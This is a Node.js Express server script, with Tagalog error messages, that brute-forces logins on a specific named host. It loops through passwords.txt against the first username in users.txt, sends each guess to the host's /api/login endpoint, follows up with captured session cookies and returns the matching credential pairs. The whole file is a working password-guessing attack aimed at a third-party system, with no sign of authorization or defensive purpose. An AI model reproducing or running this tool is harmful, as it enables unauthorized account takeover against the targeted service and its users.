import fs from 'node:fs/promises';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import express from 'express';
import axios from 'axios';

const __filename = fileURLToPath(import.meta.url);
const __dirname = path.dirname(__filename);

const app = express();
const PORT = process.env.PORT || 3000;

const BASE_URL = 'https://vision.hmwsinc.com:4200';
const USERS_FILE = path.join(__dirname, 'users.txt');
const PASSWORDS_FILE = path.join(__dirname, 'passwords.txt');

const api = axios.create({
  baseURL: BASE_URL,
  timeout: 15000,
  headers: {
    Accept: 'application/json, text/plain, */*',
    'X-Requested-With': 'XMLHttpRequest',
  },
});

app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

app.get('/', (req, res) => {
  res.sendFile(path.join(__dirname, 'public', 'index.html'));
});

async function readLinesFromFile(filePath) {
  const raw = await fs.readFile(filePath, 'utf8');
  return raw
    .split(/\r?\n/)
    .map((line) => line.trim())
    .filter(Boolean);
}

function extractCookieHeader(headers) {
  const rawCookies = headers?.['set-cookie'];
  if (!Array.isArray(rawCookies) || rawCookies.length === 0) {
    return '';
  }
  return rawCookies
    .map((cookie) => cookie.split(';')[0]?.trim())
    .filter(Boolean)
    .join('; ');
}

function isLoginSuccess(loginRes) {
  if (!loginRes || loginRes.status < 200 || loginRes.status >= 300) {
    return false;
  }

  const data = loginRes.data;
  if (typeof data === 'boolean') return data;

  if (typeof data === 'string') {
    const text = data.toLowerCase();
    if (
      text.includes('invalid') ||
      text.includes('fail') ||
      text.includes('incorrect') ||
      text.includes('error') ||
      text.includes('unauthorized')
    ) {
      return false;
    }
    return text.includes('success') || text.includes('ok') || text.includes('authenticated');
  }

  if (data && typeof data === 'object') {
    if (
      data.success === false ||
      data.ok === false ||
      data.authenticated === false ||
      data.loggedIn === false ||
      data.error
    ) {
      return false;
    }
    if (
      data.success === true ||
      data.ok === true ||
      data.authenticated === true ||
      data.loggedIn === true ||
      data.token
    ) {
      return true;
    }
  }

  return true;
}

app.post('/api/trigger-login', async (req, res) => {
  let users = [];
  let passwords = [];

  try {
    [users, passwords] = await Promise.all([
      readLinesFromFile(USERS_FILE),
      readLinesFromFile(PASSWORDS_FILE),
    ]);
  } catch {
    return res.status(500).json({
      successCount: 0,
      failedCount: 0,
      matchedList: [],
      error: 'Hindi mabasa ang users.txt o passwords.txt.',
    });
  }

  if (users.length === 0 || passwords.length === 0) {
    return res.status(400).json({
      successCount: 0,
      failedCount: 0,
      matchedList: [],
      error: 'Walang laman ang users.txt o passwords.txt.',
    });
  }

  // Isang username lang muna (unang row sa users.txt) habang row by row sa passwords.txt
  const currentUser = users[0];
  let successCount = 0;
  let failedCount = 0;
  const matchedList = [];

  for (const pass of passwords) {
    try {
      const loginRes = await api.get('/api/login', {
        params: {
          user: currentUser,
          pass,
          _t: Date.now(),
        },
        headers: {
          'Content-Type': 'application/json',
          Accept: 'application/json',
          'Cache-Control': 'no-cache',
        },
      });

      const cookieHeader = extractCookieHeader(loginRes.headers);

      if (isLoginSuccess(loginRes)) {
        if (cookieHeader) {
          await api
            .get('/', {
              params: { _t: Date.now() },
              responseType: 'text',
              headers: {
                Accept: 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
                Cookie: cookieHeader,
              },
            })
            .catch(() => {});
        }

        successCount += 1;
        matchedList.push({ username: currentUser, password: pass });
      } else {
        failedCount += 1;
      }
    } catch {
      failedCount += 1;
    }
  }

  return res.json({
    activeUser: currentUser,
    successCount,
    failedCount,
    matchedList,
  });
});

app.listen(PORT, () => {
  console.log('Server running on port ' + PORT);
});
